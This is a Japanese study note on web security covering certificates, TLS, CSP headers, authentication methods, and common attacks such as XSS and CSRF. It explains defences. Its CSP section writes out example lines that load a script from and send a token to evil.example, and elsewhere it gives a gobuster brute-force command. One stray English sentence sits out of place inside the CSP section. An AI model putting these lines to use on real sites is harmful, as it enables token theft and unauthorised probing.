# security

## 基盤技術

### 証明書

証明書は、ネット上で相手が名乗っている名前を確認するための「身分証」のようなもの。  
正確には、公開鍵と持ち主の対応を、発行元の電子署名によって証明するもの

> [!NOTE]
> - 証明書には利用者や端末を確認するクライアント証明書などもある
> - 証明書が正しくても、接続先のサイト自体が安全だと保証されるわけではない
 
- 役割

| 役割 | 身分証のたとえ | インターネットの場合 |
|---|---|---|
| 提示側 | 身分証を見せる人 | サーバー |
| 発行側 | 身分証を発行する役所 | CA(認証局) |
| 確認側 | 身分証を確認する人 | ブラウザやAWS CLI |

- 覚え方

**「大事なものを渡す前に、渡す相手を確認する」**

銀行にお金を預ける前に、その建物が本物の銀行か確認したいのと同じ。
インターネットでは利用者のブラウザやAWS CLIが、パスワードや情報を渡す前に接続先のサーバーを確認する

```text
クライアント                  サーバー
(確認する側)                 (提示する側)
     │                           │
     │──── 接続したい ───────────>│
     │<─── サーバー証明書 ────────│
     │                           │
     │ 発行元や接続先の名前を確認  │
     │                           │
     │──── 安全な通信を開始 ─────>│
```

- 証明書例

| | AWS CLIの`ca_bundle` | CloudFrontのACM証明書 |
|---|---|---|
| 何か | 信頼するCAの証明書をまとめたもの | CloudFrontが提示するサーバー証明書 |
| 誰が使うか | AWS CLI(確認する側) | CloudFront(提示する側) |
| 目的 | 接続先の証明書を検証する | ブラウザに接続先のドメインを示す |

`ca_bundle`は身分証そのものではなく、身分証を確認するための「信頼できる発行元リスト」に近いもの。

ACMは証明書を発行・管理するAWSのサービス。
CloudFrontに設定した証明書は、ブラウザに提示される「身分証」にあたる。

### TLS

- [TLS](https://kinsta.com/jp/knowledgebase/tls-vs-ssl/)とは?
  - **T**ransport **L**ayer **S**ecurity が正式名称
  - TLSはSSLよりも新しく安全なバージョン
    - SSLプロトコルのセキュリティ脆弱性が修正されている
  - TLSはSSLを完全に置き換えている
  - SSL証明書と一般的には言っても実際には「SSL/TLS証明書」
  - SSLが廃止されてもSSL証明書という名称が残っている理由は、単に昔の名残

| SSLバージョン名 | リリース日 | 概要 | TLSバージョン名 | リリース日 | 概要 |
|-|-|-|-|-|-|
| 1.0 | X | リリースされず | 1.0 | 1999年 | SSL 3.0のアップグレードとしてリリース。2020年に廃止予定 |
| 2.0 | 1995年 | 既知のセキュリティホールが原因で2011年に廃止 | 1.1 | 2006年 | 2020年に廃止予定 |
| 3.0 | 1996年 | 既知のセキュリティホールが原因で2015年に廃止 | 1.2 | 2008年 |  |
| X | X | X | 1.3 | 2018年 |  |

### CORS

- Cross−Origin Resource Sharing(クロスオリジン・リソース・シェアリング)
- ブラウザには同一オリジンポリシーがあり、例えば、Webアプリが`https://app.example.com`で動いていて、S3が`https://my-bucket.s3.ap-northeast-1.amazonaws.com`だと、オリジンが違うのでそのままでは制限される
- この制限を「この条件なら許可する」と明示するのが`CORS`

### HSTS

- **H**TTP **S**trict **T**ransport **S**ecurity は、ブラウザに対して「このサイトへは必ずHTTPSで接続せよ」と指示するレスポンスヘッダー
- HSTSが未設定の場合、以下の攻撃リスクがある
   - SSLストリッピング攻撃
     - 攻撃者がHTTPS通信をHTTPに「格下げ」し、平文で盗聴・改ざんする
   - ダウングレード攻撃
     - ユーザーが `http://` でアクセスした際、HTTPSへのリダイレクト前の一瞬を悪用される
   - Cookie盗聴
     - Secureフラグ付きCookieでも、最初のHTTPリクエストで漏洩するリスクがある

### CSP

**C**ontent **S**ecurity **P**olicy は、ブラウザに「このページが読み込み・実行・通信してよい相手」の許可リストを渡すレスポンスヘッダー。
許可リストに無いスクリプトの実行や通信は、ブラウザが拒否する

> [!NOTE]
> - W3Cで標準化されたブラウザの機能。ヘッダーはCDN・Webサーバー・アプリのどこで付けてもよい
> - XSSそのものを防ぐのではなく、XSSが起きたときの被害を抑える2つ目の防御(多層防御)。入力のサニタイズ・エスケープの代わりにはならない

<details>
    <summary>CSP詳細</summary>
    Something small enough to escape casual notice.

 - 覚え方

**「実行させない、持ち出させない」**

XSSで攻撃者がやりたいのは、スクリプトを「実行」して、盗んだ情報を外へ「持ち出す」こと。
CSPは`script-src`で実行を、`connect-src`で持ち出しを止める。
どちらか片方でも止まれば、情報は盗まれない

```text
CSPなし
  攻撃者のscript ── 実行 ──> 情報を読む ── 送信 ──> evil.example  ← 盗まれる

CSPあり
  攻撃者のscript ── ✕ script-src違反で実行されない
                   (実行されても) ── ✕ connect-src違反で送信できない
```

- CSPの有無で変わること

| 場面 | CSPなし | CSPあり |
|---|---|---|
| 混入した`<script>alert(1)</script>` | 実行される | インラインscriptなので`script-src`違反でブロック |
| `<script src="https://evil.example/x.js">` | 外部から読み込んで実行される | 許可外のホストなのでブロック |
| `fetch("https://evil.example/?t=トークン")` | 送信される | `connect-src`に無い宛先なのでブロック |

- ヘッダーの例

```text
Content-Security-Policy: default-src 'self'; script-src 'self'; connect-src 'self' https://api.example.com; object-src 'none'; base-uri 'self'
```

ディレクティブを`; `でつないで1つの値にする

- 2つのモード

| | `Content-Security-Policy`(enforce) | `Content-Security-Policy-Report-Only` |
|---|---|---|
| 違反したとき | ブロックする | ブロックせず記録だけする |
| 画面への影響 | 許可リストに漏れがあると正規の機能も壊れる | なし |
| 用途 | 本番での保護 | 導入前の影響確認、次の厳しい案の試験 |
| Consoleの文面 | `Refused to ...` | `The policy is report-only, ...` |

- いきなりenforceすると、正規の通信まで止まって画面が壊れる。Report-Onlyで違反を洗い出してからenforceに切り替えるのが定番
- 2つのヘッダーは同時に付けられ、別々に評価される。enforceで守りながら、Report-Onlyで次の厳しい案を試せる
- Report-Onlyの違反は、既定では各利用者のブラウザのConsoleに出るだけ。集めたい場合は`report-uri`/`report-to`で受け口(例 API Gateway + Lambda → CloudWatch Logs)を指定する
- Report-Onlyはブロックしないので、付けただけでは保護の効果はない

**主なディレクティブ**

`<種別>-src`は「その種類のリソースをどこから読み込んでよいか」を表す

| ディレクティブ | 対象 | `default-src`で代用されるか |
|---|---|---|
| `default-src` | 個別指定が無い`-src`の既定値 | - |
| `script-src` | JavaScript | される |
| `style-src` | CSS | される |
| `img-src` | 画像 | される |
| `font-src` | フォント | される |
| `connect-src` | fetch・XHR・WebSocketの通信先 | される |
| `frame-src` | iframeで埋め込む先 | される |
| `object-src` | `<object>`・`<embed>` | される |
| `base-uri` | `<base>`タグで書き換えられる基準URL | **されない** |
| `form-action` | フォームの送信先 | **されない** |
| `frame-ancestors` | 自分のページを埋め込んでよい親(クリックジャッキング対策。`X-Frame-Options`と同じ目的) | **されない** |

- `default-src`で代用されないものは、書かないと制限なしになる
- `script-src`は`script-src-elem`(`<script>`タグ)と`script-src-attr`(`onclick=`などの属性)に分かれる。書かなければ`script-src`の値が使われる。`style-src`も同じ

**ソースの書き方**

| 値 | 意味 |
|---|---|
| `'self'` | 同じオリジン(スキーム + ホスト + ポート) |
| `'none'` | 何も許可しない |
| `https://api.example.com` | 指定したホスト |
| `data:` / `blob:` | `data:`URL・`blob:`URL(CSSに埋め込んだ画像など) |
| `'unsafe-inline'` | インラインの`<script>`・`style=`を許可する |
| `'unsafe-eval'` | `eval`・`new Function`を許可する |
| `'sha256-...'` | 中身のハッシュが一致するインラインscriptだけ許可する |
| `'nonce-...'` | レスポンスごとの乱数が一致するインラインscriptだけ許可する |

> [!WARNING]
> `script-src`に`'unsafe-inline'`や`'unsafe-eval'`を付けると、XSS対策としての効果がほぼ無くなる。
> `style-src`の`'unsafe-inline'`は、VueなどのSPAでよくある妥協(CSS注入の被害はscript実行より小さい)

**違反ログの読み方(Chrome DevTools)**

| メッセージの書き出し | ディレクティブ |
|---|---|
| `Loading the script` | `script-src`(`script-src-elem`) |
| `Executing inline script` | `script-src`(`script-src-elem`) |
| `Connecting to` | `connect-src` |
| `Loading the image` | `img-src` |
| `Applying inline style` | `style-src` |
| `Evaluating a string as JavaScript` | `script-src`(`'unsafe-eval'`) |

- Consoleは発生順の記録、Issuesタブは種類ごとの集計で、中身は同じ違反
- Consoleのフィルタに`report-only`と入れると、CSPの違反だけを表示できる
- `chrome-extension://`の違反は、自分のブラウザの拡張機能が原因なので無視してよい
- Consoleを開く前に起きた違反は表示されないので、Consoleを開いてから再読み込みする

**付ける場所**

| 場所 | 例 |
|---|---|
| CDN | CloudFrontのレスポンスヘッダーポリシー |
| Webサーバー | nginx、Apacheの設定 |
| アプリ | Expressのミドルウェア(helmetなど) |
| HTML | `<meta http-equiv="Content-Security-Policy" content="...">`(`frame-ancestors`・`report-uri`・Report-Onlyは使えない) |

</details>

### アクセス制御

#### 認証

人物(誰であるか)の特定することを`認証`という。認証には多数の種類がある

- Basic認証(SSL/TLS推奨)
  - ユーザー名とパスワードをBase64でエンコードして送信する
  - 通信内容が平文で送信されるため、セキュリティが低い
- Digest認証
  - Basic認証の改良版
  - パスワードを平文で送信するのではなく、ハッシュ化して送信する
- セッション認証
  - クッキーにセッションIDを保存し、サーバー側でセッションIDを管理する
  - セッションIDが盗まれると、セッションハイジャックが発生する
- データベースを利用した認証
  - ユーザー情報をデータベースに保存し、認証時にデータベースと照合する
- JWT(Json Web Token)認証
  - ジョットと呼称される
  - <https://www.jwt.io/>というサイトでWEBでJWTを確認可能
  - 認証結果をサーバーサイドではなくクライアントサイドで保存する
  - 以下の3つで構成される
    - ヘッダー（Header）
    - ペイロード（Payload）※任意のデータ内容
    - 署名（Signature）
- OAuth2.0認証(SNS認証)
  - サードパーティーのアカウントを利用して認証する
  - ユーザー情報をサードパーティーに委託するため、セキュリティが低い
- OpenID Connect
  - OAuth2.0をベースにした認証プロトコル
  - 認証と認可を分離している
- 2段階認証
  - パスワードに加えて、SMSやメールで送られてくる認証コードを入力する
- SAML認証
  - シングルサインオン(SSO)のプロトコル
  - 複数のサービスに一度のログインでアクセスできる

#### 認可

認証(Authentication)された人物がどこにアクセスできるか定義するアクセス制御のこと

## 攻撃手段

### Dos攻撃

- Denial of Service attack／サービス拒否攻撃
- ウェブサイトやサーバーに対して過剰なアクセスやデータを送付するサイバー攻撃

### DDos攻撃

- Distributed Denial of Service
- 複数のコンピューターから一斉にサイバー(Dos)攻撃

### SYNフラッド

- TCPの3ウェイハンドシェイクを悪用し、大量のSYNパケットを送り付けて半開状態を飽和させるDDoS攻撃
- 攻撃者はIPを偽装することもあるが、基本的に“ターゲット ⇔ 攻撃者”の1対1通信で完結する

### UDPリフレクション攻撃

- ステートレスなUDPを利用し、第三者サーバ(リフレクタ)へ送信元IPを被害者に偽装した小さな要求を送り付ける。リフレクタは巨大な応答を被害者へ反射し、帯域を増幅(amplification)させる

### ブルートフォースアタック(総当たり攻撃)

全ての可能な組み合わせを総当たりで試し、正しい組み合わせを見つけることで、不正なアクセスを行うこと

- テストとしては以下のツールを使って再現可能
  - [gobuster](https://github.com/OJ/gobuster/pkgs/container/gobuster)
  - [seclist](https://github.com/danielmiessler/SecLists/tree/master)

```sh
# dir探索を目的とするオプション
# -u は任意のIPアドレスやホストを指定する
gobuster dir -u 0.0.0.x -w ワードリストパス
```

### Webアプリケーションへの攻撃

#### XSS

- Cross-Site Scripting(クロスサイト・スクリプティング)
- ユーザーからの入力やURLパラメータなどの不正なデータが、適切にサニタイズ（無害化）されずにWebページに反映されることで、悪意あるスクリプト(主にjavascript)が実行される
- 攻撃の種類
  - Stored XSS（永続的XSS）
    - 悪意あるスクリプトがデータベースや掲示板、コメント欄などに保存され、複数のユーザーに配信されるタイプ
  - Reflected XSS（反射型XSS）
    - 悪意あるスクリプトがリクエストに含まれ、サーバーがそのままレスポンスとして返すタイプ
  - DOM-based XSS
    - クライアントサイドのJavaScriptが、ユーザー入力を直接DOMに反映する際に発生するタイプ
- 対策
  - 入力のサニタイズとエスケープ
    - ユーザーからの入力を適切に検証・無害化する
  - [Content Security Policy(CSP)の導入](#CSP)
    - 外部スクリプトの読み込みを制限する
  - HttpOnly 属性の付与
    - クッキーへのアクセスをJavaScriptから禁止することでセッションハイジャックを防止する

#### CSRF

- Cross-Site Request Forgeries(クロスサイト・リクエスト・フォージェリ)  ※シーサーフと読まれることもあり
- 偽造サイトから情報を抜き出す
  - そのページ内に埋め込まれたフォームやリンクから、ユーザーが知らない間に送金や設定変更などの操作が実行される

- 対策
  - CSRFトークンの利用
    - サーバー側で生成した一意のトークンをフォームに埋め込み、リクエスト時にトークンを検証する
  - Refererヘッダーのチェック
    - リクエスト元が正しいサイトかどうかを確認する
  - SameSite属性付きクッキー
    - クッキーの送信を制限して、外部サイトからのリクエストでクッキーが送信されないようにする

#### SQLインジェクション

- ユーザーからの入力をそのままSQL文に埋め込むことで、データベースに対して不正な操作を行う攻撃

### ドメインフロンティング

Domain FrontingとはTLSハンドシェイク時のSNI(Server Name Indication)と、HTTPヘッダーのHostを意図的に異なるドメインに設定することで、本来アクセスできないエンドポイントに不正にリクエストを通す手法


```text
CloudFront → Regional API Gateway
  SNI: api.example.com
  Host: api.example.com   ← 一致しているので OK

TLSのSNI:   api-allowed.example.com   ← 許可されたドメイン
HTTP Host:  api-secret.example.com    ← 本来アクセスさせたくないドメイン
```

### サプライヤーチェーン攻撃

Supply Chain Attack — 直接のターゲットではなく、その「依存先」を侵害して、経由で攻撃する手法

実例
- Faker.js / Colors.js（2022） — メイン開発者が意図的にコード改ざん
- SolarWinds（2020） — 更新プログラム自体が侵害されて配布
- ua-parser-js（2021） — npm アカウント乗っ取られてマルウェア埋め込み

